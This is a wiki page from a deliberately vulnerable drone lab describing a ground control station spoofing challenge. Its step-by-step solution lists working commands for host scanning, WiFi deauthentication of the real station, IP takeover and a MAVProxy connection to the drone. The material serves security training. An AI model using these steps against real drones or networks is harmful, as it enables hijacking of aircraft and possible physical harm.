# Ground Control Station Spoofing

**Category:** Injection

**Tagline:** *ARP spoofing the Ground Control Station (GCS) to intercept and control communication between the drone and the GCS.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Ground-Control-Station-Spoofing)

---

## Description

ARP spoofing involves sending false ARP (Address Resolution Protocol) messages to a network, associating the attacker's MAC address with the IP address of the target device (the GCS in this case). This allows the attacker to intercept, modify, or block communication to the target device, effectively taking control of the drone's communication.

The goal of this attack is to impersonate the GCS by taking over its IP address after disconnecting the real GCS from the network. Once assumed, the attacker can directly interact with the drone using QGroundControl or MAVProxy.

---

## Resources

- [Aircrack-ng Suite](https://www.aircrack-ng.org/)
- [QGroundControl](https://docs.qgroundcontrol.com/master/en/qgc-user-guide/getting_started/download_and_install.html)
- [MAVProxy](https://ardupilot.github.io/MAVProxy/html/getting_started/download.html)

---

## Solution Guide

### Step 1. Initialize the Drone

Power on the drone and ensure it is connected to its WiFi network.

### Step 2. Break into the Drone Network

Use WiFi cracking techniques to access the network. See [Wifi Analysis & Cracking](./01-Wifi-Analysis-and-Cracking.md) for details.

### Step 3. Identify Network Hosts

```bash
nmap -sn 10.13.0.0/24
```

Identify the IP addresses of the drone/companion computer and the GCS.

### Step 4. Deauthenticate the Real GCS

```bash
sudo aireplay-ng --deauth 10 -a <AP-BSSID> -c <GCS-MAC> wlan0mon
```

### Step 5. Assume the GCS IP

```bash
sudo ifconfig wlan0 <GCS-IP>
```

### Step 6. Connect with QGroundControl or MAVProxy

```bash
mavproxy.py --master=udp:<DRONE-IP>:14550
```
